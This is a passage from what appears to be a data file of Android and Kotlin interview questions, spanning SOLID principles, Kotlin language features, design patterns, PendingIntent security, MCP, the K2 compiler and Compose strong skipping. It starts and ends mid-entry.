  - \`ViewModel\` survives config changes — if it does networking/DB directly, you leak connections or duplicate work on rotation
  - \`Repository\` is testable with a fake; \`ViewModel\` is testable with a fake UseCase
  - Navigation in ViewModel couples it to the NavController — extract a \`Navigator\` interface
- **Granularity guide:** if you can’t name the class without “And” or “Manager”, it’s probably doing too much. “UserRepositoryAndMapper” → split. “NetworkManager” → split into Retrofit service + Repository`,
    answer: `- Count reasons to change: if a ViewModel changes for API, schema, navigation and UX edits, split it
- Split along those axes and leave the ViewModel as the thin state holder that wires them together
- Stop splitting when a class has one reason to change — "Manager" or "And" in a name is the cue to look again`,
    followUp: `**Follow-up:** Where does the \`UserMapper\` live — in the Repository, the UseCase, or its own module?
> In its own module (or package) — the Mapper is a pure function (DTO → Domain) with no dependencies. It’s used by the Repository (when converting network response) AND by the UseCase (when converting cached DB entity). If it lives inside Repository, the UseCase can’t reuse it without depending on Repository. If it’s separate, both depend on the pure Mapper — clean dependency direction.

**Asked as: Single Responsibility Principle in Android — splitting a God ViewModel into Repository, Mapper, Navigator, and UseCase**`,
    redFlags: `- Keeps networking/DB logic in ViewModel “because it’s simpler” — survives rotation but leaks connections and duplicates work
- Calls \`NavController.navigate()\` directly in ViewModel — couples ViewModel to navigation graph, untestable without a real NavController
- Creates a “UserManager” that does everything — the “And” in the name is the smell
- Doesn’t extract a Mapper, so DTO↔Domain conversion is duplicated in Repository and UseCase`,
  },
  {
    id: 'tech-187',
    type: 'technical',
    num: 187,
    difficulty: 'M',
    star: true,
    section: 'Patterns & Principles',
    title: 'How does the Open/Closed Principle apply in Android?',
    tags: [ 'solid-principles', 'architecture', 'recyclerview' ],
    related: [ 'tech-186', 'tech-188' ],
    keyPoints: `- **The Android OCP violation:** a \`RecyclerView.Adapter\` with a giant \`when (item.viewType) { TYPE_HEADER -> ...; TYPE_USER -> ...; TYPE_AD -> ... }\` in \`onBindViewHolder\`. Adding a 4th item type means:
  1. Modify the \`when\` in \`onBindViewHolder\`
  2. Modify \`getItemViewType\`
  3. Modify \`onCreateViewHolder\`
  4. Risk breaking existing types
- **OCP-compliant fix: sealed class hierarchy + delegate adapters**

\`\`\`kotlin
sealed interface ListItem {
    data class Header(val title: String) : ListItem
    data class User(val profile: UserProfile) : ListItem
    data class Ad(val campaign: AdCampaign) : ListItem
}

class HeaderAdapter : ListItemAdapter<ListItem.Header> { ... }
class UserAdapter : ListItemAdapter<ListItem.User> { ... }
class AdAdapter : ListItemAdapter<ListItem.Ad> { ... }

class CompositeAdapter(private val delegates: List<ListItemAdapter<*>>) : RecyclerView.Adapter<Any>() { ... }
\`\`\`

  Adding a 5th type = new sealed subclass + new delegate adapter. ZERO changes to existing code
- **Plugin architecture / feature modules:** dynamic feature modules (\`dynamicFeatures = [":feature:chat", ":feature:payments"]\`) are OCP at the module level — the base app doesn’t know about the features; features register themselves via a common interface (e.g. \`FeatureModule.initialize(context)\`). Adding a feature = new module, no base app changes
- **Hilt modules as OCP:** a library defines \`@InstallIn(SingletonComponent::class) interface AnalyticsModule { @Binds fun bindTracker(impl: FirebaseTracker): Tracker }\`. App adds a new tracker by adding a new module implementing \`Tracker\` — the library code never changes
- **When NOT to over-apply:** a simple \`when\` with 2-3 cases that never change is fine. OCP has a cost (indirection, more files). Apply where change is *frequent* or *unpredictable*`,
    answer: `- Spend OCP where new variants keep arriving (list item types, features, analytics sinks) — not on a stable two-case \`when\`
- Make the extension point additive: one sealed subtype plus one delegate per variant, existing code untouched
- Module and DI boundaries are the same idea at a larger scale: a new feature or tracker is a new module`,
    followUp: `**Follow-up:** What’s the runtime cost of the delegate-adapter approach vs a single Adapter with a when()?
> Negligible. \`CompositeAdapter\` typically uses a \`Map<Int, ListItemAdapter<*>>\` keyed by \`viewType\` — \`onBindViewHolder\` does a map lookup (O(1)) and delegates. The \`when\` in a monolithic adapter is also O(1). The difference is compile-time safety: sealed class guarantees exhaustive handling; a \`when\` on an Int viewType can miss a case silently.

**Follow-up:** Where do sealed hierarchies fit in plugin architectures and feature modules?`,
    redFlags: `- Applies sealed hierarchy + delegates to a 2-item-type list that never changes — YAGNI
- Creates a new interface for every tiny variation instead of using sealed classes
- Thinks OCP means “never modify any class ever” — it means “extend without modifying *the code that changes frequently*”
- Treats SOLID as a checklist to apply uniformly rather than a set of tensions to balance (e.g. over-applying ISP fragments a simple callback into five interfaces for no real benefit)`,
  },
  {
    id: 'tech-188',
    type: 'technical',
    num: 188,
    difficulty: 'M',
    star: true,
    section: 'Patterns & Principles',
    title: 'How does the Liskov Substitution Principle apply in Android?',
    tags: [ 'solid-principles', 'architecture', 'testing' ],
    related: [ 'tech-187', 'tech-189', 'tech-61' ],
    keyPoints: `- **LSP in plain terms:** if code works with a \`UserRepository\` interface, it must work identically with \`FakeUserRepository\` (test), \`OfflineUserRepository\` (offline mode), and \`RealUserRepository\` (production). No “but the fake throws on this method”
- **Android LSP violation #1: incomplete test doubles**

\`\`\`kotlin
interface UserRepository { suspend fun getUser(id: String): Result<User>; suspend fun updateProfile(p: Profile): Result<Unit> }
class FakeUserRepository : UserRepository {
    override suspend fun getUser(id: String) = Result.success(User(...))
    override suspend fun updateProfile(p: Profile) = throw NotImplementedError() // VIOLATION
}
\`\`\`

  A test using \`getUser\` passes; a test using \`updateProfile\` crashes. The fake is NOT substitutable
- **Fix:** implement every method with real (in-memory) behaviour, even if simplified — and run the fake through the same contract tests as the real implementation
- **Android LSP violation #2: a broken behavioural contract** — the signatures match, the promise doesn't. \`UserRepository\` promises its \`suspend\` functions are main-safe; an \`OfflineUserRepository\` that does blocking disk IO without \`withContext(Dispatchers.IO)\` compiles fine but ANRs when the ViewModel calls it from \`viewModelScope\` (Main). Same with \`observeUser(): Flow<User>\` documented as "re-emits on every change": an implementation that emits once and completes silently breaks every caller that expects live updates. LSP is about honouring preconditions, postconditions and invariants — not just types (sealed-\`when\` exhaustiveness, by contrast, is a compiler check, not an LSP concern)
- **Android LSP violation #3: ViewModel fakes that don’t honor \`viewModelScope\`** — a fake ViewModel that doesn’t cancel its work when \`onCleared()\` is called breaks the contract that \`viewModelScope\` enforces
- **Composition over inheritance:** the classic \`Bird → Ostrich\` violation. In Android, prefer \`interface Repository\` + implementations over \`abstract class BaseRepository\` — composition (DI) avoids LSP traps entirely`,
    answer: `- Judge substitutability by behaviour, not by whether it compiles — threading, completion and error promises are part of the contract
- Write the contract down once as a shared test suite and run every implementation, fakes included, through it
- Prefer interface + DI composition over deep \`Base*\` class hierarchies; there is less inherited behaviour to break`,
    followUp: `**Follow-up:** Does a MockK \`mockk<UserRepository>()\` make a test double LSP-compliant for free?
> No. A strict \`mockk<T>()\` throws \`MockKException\` on any call you haven't stubbed with \`every { }\`; only \`mockk<T>(relaxed = true)\` returns defaults (\`0\`, \`false\`, empty, or a nested relaxed mock). Neither encodes the real behavioural contract — a relaxed mock returning an empty user for every id is still not substitutable for the real repository. A hand-written fake, by contrast, stops compiling the moment the interface gains an abstract method, which is a useful forcing function.

**Follow-up:** What behavioural contracts, such as main-safety and thread safety, must a fake honour?`,
    redFlags: `- Writes a \`FakeRepository\` that throws \`NotImplementedError\` on half the methods
- Adds a new interface method with a default body and never checks what the fake now silently inherits
- Uses \`abstract class BaseRepository\` with concrete methods — forces subclasses into an inheritance hierarchy that violates LSP when they override incorrectly
- Never runs the fake through the same contract tests as the real implementation — a fake is code that needs tests too`,
  },
  {
    id: 'tech-189',
    type: 'technical',
    num: 189,
    difficulty: 'M',
    star: true,
    section: 'Patterns & Principles',
    title: 'How does the Interface Segregation Principle apply in Android?',
    tags: [ 'solid-principles', 'architecture', 'callbacks' ],
    related: [ 'tech-188', 'tech-190' ],
    keyPoints: `- **The Android ISP violation:** a fat callback interface

\`\`\`kotlin
interface ApiCallback<T> {
    fun onSuccess(data: T)
    fun onError(error: Throwable)
    fun onProgress(percent: Int)
    fun onCancelled()
    fun onRetry(attempt: Int)
}
\`\`\`

  Every caller must implement all 5 methods — even if it only cares about \`onSuccess\`. Result: empty stubs, copy-paste boilerplate, “implement interface” generates 5 methods you delete 4 of
- **ISP fix #1: split into focused single-method interfaces (or lambdas)**

\`\`\`kotlin
typealias OnSuccess<T> = (T) -> Unit
typealias OnError = (Throwable) -> Unit
typealias OnProgress = (Int) -> Unit
// Caller passes only what it needs: repo.fetch { onSuccess = { ... }, onError = { ... } }
\`\`\`

  Or nullable lambdas: \`fun fetch(onSuccess: OnSuccess<T>? = null, onError: OnError? = null, onProgress: OnProgress? = null)\`
- **ISP fix #2: \`LifecycleObserver\` and \`DefaultLifecycleObserver\`** — \`LifecycleObserver\` itself is a *marker* interface with no methods (events used to arrive via the now-deprecated \`@OnLifecycleEvent\` annotations). \`DefaultLifecycleObserver\` extends it with six callbacks — \`onCreate\`, \`onStart\`, \`onResume\`, \`onPause\`, \`onStop\`, \`onDestroy\` — each with an empty default body, so you override ONLY the events you care about. (\`LifecycleEventObserver\` is the single-method alternative: one \`onStateChanged(owner, event)\`.) This is ISP in the framework itself
- **ISP fix #3: \`RecyclerView.Adapter\` callbacks** — \`onBindViewHolder\`, \`onCreateViewHolder\`, \`getItemCount\` are separate methods. A \`ListAdapter\` only requires \`onCreateViewHolder\` + \`onBindViewHolder\` + \`DiffCallback\`; \`getItemCount\` is already implemented from the submitted list. You don’t implement what you don’t need
- **When NOT to over-segment:** a callback with 2-3 methods that are *always* used together (e.g. \`onResult(success: Boolean, data: T?)\`) is fine. ISP applies when callers *consistently* ignore subsets of methods`,
    answer: `- Segregate when callers consistently ignore part of an interface; the empty stubs are the signal
- In Kotlin the cheapest fix is lambdas or default method bodies — not a new interface per method
- Keep methods that are always used together in one contract; splitting those is fragmentation`,
    followUp: `**Follow-up:** Why does \`DefaultLifecycleObserver\` use six empty default methods instead of six separate one-method interfaces?
> Because a \`LifecycleOwner\` registers *one* observer that receives multiple events over its lifetime. Splitting into six interfaces would mean registering six separate observers — more boilerplate, more registration calls, and the lifecycle events are inherently related (a component that cares about \`ON_START\` usually also cares about \`ON_STOP\`). Empty defaults give you the best of both: single registration, but implement only what you need.`,
    redFlags: `- Creates \`OnSuccessListener\`, \`OnErrorListener\`, \`OnProgressListener\` as separate interfaces but then requires all 3 in the caller anyway — that’s not segregation, that’s fragmentation
- Still writes \`@OnLifecycleEvent\`-annotated methods on a bare \`LifecycleObserver\` (deprecated, reflection/kapt-based) instead of \`DefaultLifecycleObserver\`
- Uses a fat callback “for consistency” even when 80% of callers only use \`onSuccess\`
- Over-segments a simple \`onResult(success, data)\` into two lambdas — adds ceremony for no benefit`,
  },
  {
    id: 'tech-190',
    type: 'technical',
    num: 190,
    difficulty: 'M',
    star: true,
    section: 'Patterns & Principles',
    title: 'How does the Dependency Inversion Principle apply in Android?',
    tags: [ 'solid-principles', 'architecture', 'di', 'hilt' ],
    related: [ 'tech-185', 'tech-189', 'tech-45' ],
    keyPoints: `- **The Android DIP violation:** a \`UserProfileViewModel\` that does \`private val retrofit = Retrofit.Builder()...build(); private val api = retrofit.create(ApiService::class.java)\` — the ViewModel (high-level policy) depends on Retrofit/OkHttp/Room (low-level details). Changing the network lib means changing the ViewModel
- **DIP fix: depend on abstractions, not concretions**

\`\`\`kotlin
// Abstraction (owned by high-level module — the domain)
interface UserRepository {
    suspend fun getUser(id: String): Result<User>
}

// Low-level implementation (owned by data module)
class UserRepositoryImpl @Inject constructor(
    private val api: ApiService,  // Retrofit detail
    private val dao: UserDao      // Room detail
) : UserRepository { ... }

// High-level module (ViewModel) depends ONLY on the interface
@HiltViewModel
class UserProfileViewModel @Inject constructor(
    private val repo: UserRepository  // NOT Retrofit, NOT Room
) : ViewModel() { ... }
\`\`\`

- **Hilt modules wire the inversion:** the \`@Module\` that binds \`UserRepository\` to \`UserRepositoryImpl\` lives in the *data* module (low-level). The \`ViewModel\` (in \`feature\` or \`presentation\` module) has no dependency on the data module — it only sees the interface
- **Why this enables testability:** test module binds \`UserRepository\` to \`FakeUserRepository\`. ViewModel test uses the fake — no network, no DB, deterministic
- **Why this enables swap:** offline mode = bind \`UserRepository\` to \`OfflineUserRepository\`. Different build flavor = bind to \`MockUserRepository\`. ViewModel code unchanged
- **The rule:** \`ViewModel\` constructor params = ONLY interfaces from the domain layer. If you see \`Retrofit\`, \`RoomDatabase\`, \`OkHttpClient\`, \`SharedPreferences\`, \`WorkManager\` in a ViewModel constructor — that’s a DIP violation. Wrap them in a Repository/UseCase interface`,
    answer: `- Review test: read a ViewModel's constructor — any framework or IO type there is a DIP violation
- Let the consumer own the interface and the data layer implement it; the module arrows then follow Clean Architecture's inward rule (tech-45)
- Swapping fakes, offline or flavor-specific implementations without touching the ViewModel is the payoff`,
    followUp: `**Follow-up:** Which SOLID principle does Dependency Injection most directly serve?
> Dependency Inversion — DI frameworks (Hilt, Koin) are mechanical tools for wiring abstractions to implementations at the composition root, but the principle itself is about depending on interfaces, which DI just automates. You can honour DIP with hand-written constructors and no framework at all.

**Follow-up:** Why should ViewModels never construct Retrofit or Room, and what breaks when they do?`,
    redFlags: `- Passes \`Retrofit\`, \`RoomDatabase\`, \`OkHttpClient\`, \`SharedPreferences\` to a ViewModel constructor
- Defines the Repository interface in the data module (backwards — interface belongs to the consumer/domain)
- Uses \`@Inject\` constructor on ViewModel but the provided type is a concrete class, not an interface
- Thinks DIP = “use interfaces” — it’s “high-level modules should not depend on low-level modules; both depend on abstractions”`,
  },
  {
    id: 'tech-191',
    type: 'technical',
    num: 191,
    difficulty: 'E',
    star: false,
    section: 'Kotlin',
    title: 'How does Kotlin express static members?',
    tags: [ 'oop', 'static', 'companion-object', 'kotlin', 'java', 'palo-alto' ],
    related: [ 'tech-170', 'tech-185', 'tech-119' ],
    keyPoints: `- **Instance member**: one copy per object, reached through an instance (\`user.name\`); every object has its own value
- **Static member (Java)**: one copy per class, shared by all instances and reached through the class name (\`Counter.total\`). It has no \`this\`, so it cannot read instance fields without being handed an object. Java static methods are hidden, not overridden
- **Kotlin has no \`static\` keyword**: use top-level functions and properties, an \`object\` declaration, or a \`companion object\`. Add \`@JvmStatic\` / \`@JvmField\` when Java callers need a real static
- **"Static class" depends on the language**: in Java only a *nested* class can be \`static\` (no hidden reference to the outer instance), and it can be extended unless it is \`final\`. In C# a \`static class\` is implicitly sealed and cannot be inherited. A Kotlin nested class (no \`inner\`) behaves like a Java static nested class; \`inner\` keeps an outer reference
- **Kotlin classes are \`final\` by default**: to inherit from a class (nested or not) it must be \`open\`, \`abstract\` or \`sealed\`
- **Pitfalls**: static or companion state is shared mutable state, so it needs thread-safety and leaks between tests (tech-185); an \`inner\` class (or a non-static Java inner class) holds its outer instance and can leak an Activity (tech-10)`,
    answer: `- Instance member: one copy per object. Static member: one copy per class, shared and reached through the class name, with no \`this\`
- Kotlin has no \`static\`: use a \`companion object\` or \`object\` (\`@JvmStatic\` for Java callers)
- Whether a "static class" can be inherited depends on the language: yes for a Java static nested class unless \`final\`, no for a C# \`static class\`; in Kotlin the parent must be \`open\``,
    followUp: `**Follow-up:** Why can a static method not use instance fields?
> It is called on the class, so there is no object (no \`this\`) whose fields it could read. It would need an instance passed in as a parameter.

**Follow-up:** What is the difference between a static member and an instance member in Kotlin?`,
    redFlags: `- Says static just means "accessible without an object" and never mentions the single shared copy
- Answers "can a static class be inherited" without asking which language
- Keeps mutable state in a \`companion object\` and ignores thread-safety and test leakage`,
  },
  {
    id: 'tech-192',
    type: 'technical',
    num: 192,
    difficulty: 'M',
    star: false,
    section: 'Kotlin',
    title: 'Abstract class vs interface in Kotlin: what is the difference?',
    tags: [ 'oop', 'abstract-class', 'interface', 'dynamic-dispatch', 'kotlin', 'palo-alto' ],
    related: [ 'tech-170', 'tech-189', 'tech-193', 'tech-187' ],
    keyPoints: `- **Abstract class**: can hold state (fields, constructors) and mix implemented members with \`abstract\` ones; it cannot be instantiated and a class extends only one. It is not required to declare any abstract member
- **Interface**: a contract. Since Java 8 and in Kotlin it can carry default method bodies, but it has no backing state; a class can implement many
- **Choose**: an abstract class for a shared base with state and partial behaviour (an "is-a" family); an interface for a capability unrelated types share ("can-do"), and because it is the only way to get several supertypes (tech-170)
- **Virtual method** (C++ / C# term): the implementation is chosen by the object's *runtime* type, so an override runs even through a base-type reference. In Java every non-\`final\`, non-\`static\`, non-\`private\` method is virtual. In Kotlin members are \`final\` by default: mark them \`open\`, \`abstract\` or \`override\` (which stays open unless marked \`final\`)
- **Subclass that skips abstract members**: compile error unless that subclass is also \`abstract\`, which passes the obligation down; nothing can be instantiated until a concrete subclass implements every abstract member
- **Workarounds when you need only some**: give the base members default bodies (\`open\`), split the contract into smaller interfaces so each class implements only what it uses (Interface Segregation, tech-189), or delegate with \`by\``,
    answer: `- Abstract class: shared state plus partial behaviour, single inheritance. Interface: a capability contract with optional default bodies, many per class
- "Virtual" means the override is picked by runtime type; Kotlin members are final unless marked \`open\`, \`abstract\` or \`override\`
- A concrete subclass must implement every abstract member; otherwise it must be declared \`abstract\` too`,
    followUp: `**Follow-up:** My base class has four abstract functions and I only need two. What are my options?
> Give the base members \`open\` default bodies, split the contract into smaller interfaces so each class implements only its own, or delegate with \`by\`. Leaving members unimplemented only compiles if the subclass is itself \`abstract\`.

**Follow-up:** What happens if a subclass does not implement every abstract member?`,
    redFlags: `- Says an abstract class must have at least one abstract method
- Says interfaces cannot contain any implementation (true only before Java 8, and for state)
- Does not know Kotlin classes and members are \`final\` by default
- Has not heard of "virtual" and cannot describe dynamic dispatch in other words`,
  },
  {
    id: 'tech-193',
    type: 'technical',
    num: 193,
    difficulty: 'E',
    star: false,
    section: 'Kotlin',
    title: 'What is polymorphism, and how does Kotlin achieve it?',
    tags: [ 'oop', 'polymorphism', 'constructors', 'kotlin', 'palo-alto' ],
    related: [ 'tech-192', 'tech-187', 'tech-181', 'tech-170' ],
    keyPoints: `- **Polymorphism**: one call, different behaviour depending on the object. **Subtype (runtime) polymorphism**: a \`Animal\` reference calls \`talk()\` and the \`Dog\` or \`Cat\` override runs, chosen by the object's actual type (dynamic dispatch). **Compile-time polymorphism**: overloading, where the compiler picks among same-named functions by their parameter types
- **How in Kotlin**: an \`open\` / \`abstract\` member or an interface method, plus \`override\` in each subtype. Callers depend only on the base type, so adding a subtype needs no caller change (Open/Closed, tech-187)
- **Constructor overloading**: several constructors with different parameter lists, selected at compile time by the arguments
- **Kotlin**: default and named arguments replace most overloads (\`class User(val name: String, val age: Int = 0)\`); secondary constructors delegate with \`this(...)\` for the rest; \`@JvmOverloads\` generates the overloads Java callers need
- **Pitfalls**: overload resolution uses the *declared* type, not the runtime type, so overloading is not polymorphism; a pile of overloads hides intent, so prefer default arguments, a factory function or a Builder (tech-181)`,
    answer: `- Polymorphism: the same call runs different code per object; subtype polymorphism picks the override by runtime type (dynamic dispatch), overloading is resolved at compile time
- Achieve it with an \`open\` / \`abstract\` member or interface and \`override\` in each subtype
- Constructor overloading is several constructors with different parameters; in Kotlin prefer default and named arguments, with \`@JvmOverloads\` for Java callers`,
    followUp: `**Follow-up:** Both \`speak(a: Animal)\` and \`speak(d: Dog)\` exist. Which one runs for \`speak(animal)\` when \`animal\` is declared as \`Animal\` but holds a \`Dog\`?
> The \`Animal\` overload. Overload resolution uses the declared type at compile time; only overridden members dispatch on the runtime type.

**Follow-up:** How is polymorphism achieved in Kotlin, and how does it reduce the need for constructor overloading?`,
    redFlags: `- Defines polymorphism only as "same name, different behaviour" with no runtime vs compile-time split
- Mixes up overloading and overriding
- Writes five overloaded constructors in Kotlin instead of default arguments`,
  },
  {
    id: 'tech-194',
    type: 'technical',
    num: 194,
    difficulty: 'M',
    star: true,
    section: 'Patterns & Principles',
    title: 'Where does the Strategy pattern appear in Android?',
    tags: [ 'design-patterns', 'behavioral', 'strategy', 'kotlin', 'palo-alto' ],
    related: [ 'tech-185', 'tech-187', 'tech-181', 'tech-182', 'tech-183' ],
    keyPoints: `- **Strategy** is a **behavioural** pattern (not creational): define a family of interchangeable algorithms behind one interface, hold one in a context object, and swap it at runtime without changing the context
- **Shape**: \`interface SortStrategy { fun sort(items: List<Int>): List<Int> }\`, concrete strategies (\`QuickSort\`, \`MergeSort\`), and a context (\`class Sorter(private var strategy: SortStrategy)\`) that delegates to the current one
- **Kotlin shortcut**: when a strategy is one function, pass a lambda or function type (\`(Int, Int) -> Int\`); use a full interface only when strategies carry state or several methods
- **Android examples**: a \`Comparator\` passed to \`sortedWith\`, \`RecyclerView.LayoutManager\` (linear vs grid), \`Interpolator\` for animations, a \`CoroutineDispatcher\` or \`Executor\` choosing where work runs, a payment method chosen at checkout
- **Why it beats an \`if\` / \`when\` on a type flag**: adding an algorithm is a new class, not an edit to the context (Open/Closed, tech-187), and each strategy is testable alone
- **Strategy vs State vs Factory**: State also swaps behaviour, but the object changes it itself as it moves between states; a Factory only creates objects (creational) and is often what *selects* the strategy`,
    answer: `- Strategy (behavioural): put interchangeable algorithms behind one interface and let the context hold and swap one at runtime
- In Kotlin a function type or lambda is often enough; use an interface when strategies have state
- Android examples: \`Comparator\`, \`LayoutManager\`, \`Interpolator\`, \`CoroutineDispatcher\``,
    followUp: `**Follow-up:** How is Strategy different from State?
> Both delegate to an interchangeable object. With Strategy the client picks the algorithm and it usually stays fixed; with State the object swaps its own behaviour as its state changes, and the states usually know the transitions between them.

**Asked as: What is the Strategy pattern, which category is it, and where does it appear in Android?**`,
    redFlags: `- Calls Strategy a creational pattern
- Replaces the pattern with a growing \`when (type)\` inside the context
- Builds an interface and three classes for something one lambda would express`,
  },
  {
    id: 'tech-195',
    type: 'technical',
    num: 195,
    difficulty: 'M',
    star: true,
    section: 'Android Core',
    title: 'Intent vs PendingIntent: what is the difference?',
    tags: [ 'intents', 'pendingintent', 'security', 'android-components', 'palo-alto' ],
    related: [ 'tech-69', 'tech-70', 'tech-33' ],
    keyPoints: `- **Intent**: a message describing an operation (action, data, target component) that *you* run now with \`startActivity\`, \`startService\` or \`sendBroadcast\`
- **PendingIntent**: a token held by the system that wraps an Intent plus the right to run it. You hand it to another process (NotificationManager, AlarmManager, an app-widget host, geofencing, media controls) and it fires the Intent later **as your app**, with your identity and permissions, even if your process is gone
- **Created with** \`PendingIntent.getActivity\`, \`getService\`, \`getForegroundService\` or \`getBroadcast\`. The request code keeps separate PendingIntents apart for otherwise equal Intents (Intent equality ignores extras)
- **Flags**: \`FLAG_IMMUTABLE\` means the receiver cannot fill in or change unset Intent fields (the default choice); \`FLAG_MUTABLE\` is needed only when the receiver must add data, such as inline reply or bubbles. Apps targeting Android 12 (API 31) must specify one of them
- **Reuse flags**: \`FLAG_UPDATE_CURRENT\` keeps the token and replaces extras, \`FLAG_CANCEL_CURRENT\` replaces the token, \`FLAG_ONE_SHOT\` allows a single send
- **Security**: a mutable PendingIntent wrapping an *implicit* or empty Intent lets another app fill in the target and send it with your privileges (PendingIntent hijacking). Use explicit Intents and \`FLAG_IMMUTABLE\`
- **It is not a result mechanism**: getting a result back from an Activity is the Activity Result API on a normal Intent; a PendingIntent means "run this later on my behalf"

\`\`\`kotlin
val pi = PendingIntent.getActivity(
    context, 0, Intent(context, DetailActivity::class.java),
    PendingIntent.FLAG_IMMUTABLE or PendingIntent.FLAG_UPDATE_CURRENT,
)
NotificationCompat.Builder(context, CHANNEL_ID).setContentIntent(pi)
\`\`\``,
    answer: `- An Intent is a request you run now; a PendingIntent wraps one so another process (notification, alarm, widget) can run it later with your app's identity
- Default to \`FLAG_IMMUTABLE\` and explicit Intents; use \`FLAG_MUTABLE\` only when the receiver must add data (inline reply)
- It is not about getting a result back; that is the Activity Result API`,
    followUp: `**Follow-up:** Why did Android 12 force you to choose a mutability flag?
> A mutable PendingIntent built from an implicit or empty Intent can be completed by any app that receives it, and that app then runs it with your permissions. Forcing the choice makes immutable the deliberate default.`,
    redFlags: `- Says a PendingIntent "waits for a response", or confuses it with \`startActivityForResult\`
- Creates mutable PendingIntents that wrap implicit Intents
- Does not know it runs with the creating app's permissions
- Reuses one request code and wonders why the extras do not update`,
  },
  {
    id: 'tech-196',
    type: 'technical',
    num: 196,
    difficulty: 'M',
    star: false,
    section: 'AI & Tooling',
    title: 'What is MCP (Model Context Protocol), and how does it let AI applications use external tools and data?',
    tags: [ 'ai', 'mcp', 'palo-alto' ],
    related: [ 'tech-214', 'tech-216', 'tech-219' ],
    keyPoints: `- **MCP = Model Context Protocol**: an open protocol, introduced by Anthropic, that standardises how an AI application gets tools and context from external systems, so each tool does not need a custom integration per AI app
- **Participants**: an **MCP host** (the AI application, e.g. an IDE or desktop assistant) creates one **MCP client** per **MCP server**; each client keeps a dedicated connection to its server. A server is any program that provides context, running locally or remotely
- **Server primitives**: **tools** (functions the model can call, such as a database query), **resources** (data for context, such as file contents), **prompts** (reusable templates). Clients discover them with \`*/list\` calls (\`tools/list\`) and use them with \`tools/call\` and friends
- **Messages**: JSON-RPC 2.0 requests, responses and notifications, so a server can tell clients when its tool list changes
- **Transports**: **stdio** for local servers started as a process on the same machine, and **Streamable HTTP** for remote servers, which supports standard HTTP authentication and recommends OAuth
- **Why it matters**: tools describe themselves with a name, description and JSON-schema input, so an agent knows exactly what it can ask a tool and how, instead of scraping or guessing; it is a structured, discoverable layer, not a replacement for the tool's own API
- **Risks to name**: a connected server can read data and perform actions, so scope its permissions, authenticate remote servers, and treat tool output as untrusted input (prompt injection)`,
    answer: `- MCP (Model Context Protocol) is an open protocol from Anthropic for connecting AI applications to external tools and data in a standard, discoverable way
- A host creates one client per server; servers expose tools, resources and prompts over JSON-RPC, via stdio (local) or Streamable HTTP (remote)
- Agents learn what a tool can do from its schema instead of guessing; scope permissions and treat tool output as untrusted`,
    followUp: `**Follow-up:** How is an MCP tool different from just calling a REST API from the model?
> The REST API is the underlying capability. An MCP server wraps it with a self-describing contract (name, description, input schema) and a uniform way to list and call it, so any MCP client can discover and use it without bespoke glue code. The protocol standardises the access, not the capability.`,
    redFlags: `- Expands MCP wrongly (for example "module context protocol")
- Describes it as a new model or an LLM feature rather than a protocol between an app and tool servers
- Ignores security: a connected server can act with the user's data and permissions`,
  },
  {
    id: 'tech-197',
    type: 'technical',
    num: 197,
    difficulty: 'H',
    star: true,
    section: 'Kotlin',
    title: 'What is the K2 compiler in Kotlin 2.x, and what actually changed for Android developers?',
    tags: [ 'kotlin', 'k2', 'compiler', 'build', 'kotlin-2' ],
    related: [ 'tech-107', 'tech-198', 'tech-60', 'tech-203' ],
    keyPoints: `- **What K2 is**: a rewritten compiler **frontend** (parsing, resolution, type inference, diagnostics) built on a new representation (FIR). It became stable and the default in **Kotlin 2.0**. The backends (JVM, Native, JS, Wasm) were already unified on IR; K2 unifies the frontend across all platforms too.
- **Speed**: the new frontend is substantially faster, so clean and incremental builds speed up most in analysis-heavy modules; the IDE's K2 mode reuses the same frontend, so highlighting and the compiler agree.
- **Smarter smart casts** — code that needed \`as\` or \`!!\` under K1 now compiles:
  - a local \`val isCat = animal is Cat\` then \`if (isCat) animal.purr()\`
  - \`if (x is A || x is B)\` smart-casts to their closest common supertype
  - type checks carry into lambdas of inline functions and across \`try/catch/finally\`
- **Compose compiler moved into the Kotlin repo**: apply \`org.jetbrains.kotlin.plugin.compose\` with the same version as Kotlin. The old Compose-compiler-to-Kotlin compatibility table and \`kotlinCompilerExtensionVersion\` are gone; options live in the \`composeCompiler { }\` block.
- **Migration costs**:
  - compiler plugins must support K2 — check every one you use (Parcelize, serialization, Compose, third-party)
  - kapt is in maintenance mode; move annotation processing to **KSP** (Room, Hilt, Moshi all support it)
  - \`kotlinOptions { }\` is replaced by the \`compilerOptions { }\` DSL
  - a few K1 bugs became real errors, so a large codebase can see a handful of new compile errors
- **Language features after 2.0** arrive on top of K2 — e.g. guard conditions in \`when\`, non-local \`break\`/\`continue\` and multi-dollar string interpolation (stable in 2.2), with context parameters in preview.

\`\`\`kotlin
// Compiles under K2; K1 needed a cast
fun sound(animal: Animal) {
    val isCat = animal is Cat
    if (isCat) animal.purr()
}
\`\`\``,
    answer: `- K2 is the new compiler frontend (FIR), stable and default since Kotlin 2.0: faster builds and the same analysis in the IDE
- Visible wins: smarter smart casts; the Compose compiler now ships with Kotlin via the \`org.jetbrains.kotlin.plugin.compose\` plugin
- Migration work: K2-compatible compiler plugins, kapt → KSP, \`kotlinOptions\` → \`compilerOptions\``,
    followUp: `**Follow-up:** After upgrading to Kotlin 2.0 the build fails with "Compose compiler plugin is required". Why?
> Since 2.0 the Compose compiler is a Kotlin compiler plugin released with Kotlin. Add the \`org.jetbrains.kotlin.plugin.compose\` Gradle plugin at the Kotlin version and remove \`composeOptions.kotlinCompilerExtensionVersion\`.`,
    redFlags: `- Thinks K2 is a new language version with breaking syntax rather than a new compiler frontend
- Still pins a separate Compose compiler version against a Kotlin 2.x build
- Plans to stay on kapt indefinitely`,
  },
  {
    id: 'tech-198',
    type: 'technical',
    num: 198,
    difficulty: 'H',
    star: true,
    section: 'Jetpack',
    title: 'What is Compose strong skipping mode?',
    tags: [ 'compose', 'recomposition', 'stability', 'strong-skipping', 'performance' ],
    related: [ 'tech-108', 'tech-120', 'tech-138', 'tech-197' ],
    keyPoints: `- **Before**: a restartable composable was skippable only if **every** parameter was stable. One \`List<Item>\` or a class from a non-Compose module made it re-run whenever its parent did.
- **With strong skipping** (enabled by default in the Compose compiler shipped with Kotlin 2.0.20+):
  - every restartable composable becomes skippable, whatever its parameter types
  - **stable** parameters are compared with \`equals\` (as before)
  - **unstable** parameters are compared by **instance identity** (\`===\`)
  - lambdas created inside a composable are **automatically remembered**, keyed on their captured values (stable captures by \`equals\`, unstable by identity), so inline \`onClick = { vm.select(item) }\` no longer breaks skipping
